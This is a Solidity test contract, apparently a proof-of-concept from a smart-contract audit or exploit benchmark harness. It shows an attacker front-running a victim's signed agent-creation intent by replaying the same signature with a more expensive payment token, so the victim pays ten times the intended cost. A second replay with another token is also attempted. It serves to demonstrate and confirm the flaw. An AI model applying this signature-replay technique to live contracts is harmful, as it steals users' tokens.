// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_558_L11_r1 is ExhibitHarness {
    MockERC20 public expensiveToken;

    function _setup() private {
        expensiveToken = new MockERC20();
        _measureToken(address(expensiveToken));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.addPaymentAddress(address(expensiveToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setCreateAgentTokenCost(address(expensiveToken), 1000e18);

        address victim = vm.addr(0xA11CE);
        mockToken.mint(victim, 10_000e18);
        expensiveToken.mint(victim, 10_000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        expensiveToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_extra_approval", 1);

        _setup();

        address victim = vm.addr(0xA11CE);
        _victim(victim);
        _protocol(address(blueprint));

        // Victim signs intent: create agent paying with mockToken (100e18)
        string memory proposal = "proposal";
        string memory url = "https://app.crestal.network";
        (bytes memory sig, ) = generateSignature(projectId, proposal, url);

        address attackerA = makeAddr("attackerA");
        address attackerB = makeAddr("attackerB");
        _attacker(attackerA);
        _attacker(attackerB);

        // Attacker A front-runs: same signature, but expensiveToken (1000e18)
        vm.prank(attackerA);
        blueprint.createAgentWithTokenWithSig(projectId, proposal, address(0), url, address(expensiveToken), sig);

        // Victim's own intended transaction would now revert (projectId taken),
        // and the victim was charged 1000e18 instead of 100e18.
        uint256 victimExpensive = expensiveToken.balanceOf(victim);
        uint256 victimCheap = mockToken.balanceOf(victim);
        assertEq(victimExpensive, 10_000e18 - 1000e18, "victim not charged expensive token");
        assertEq(victimCheap, 10_000e18, "victim should not have paid via intended token");

        // Attacker B replays the same signature with a different tokenAddress
        vm.prank(attackerB);
        try blueprint.createAgentWithTokenWithSig(projectId, proposal, address(0), url, address(mockToken), sig) {
            // if replay succeeds, victim charged again
            assertTrue(mockToken.balanceOf(victim) < 10_000e18, "replay charged nothing");
        } catch {
            // replay blocked by projectId-exists; front-run harm already demonstrated
        }
    }
}
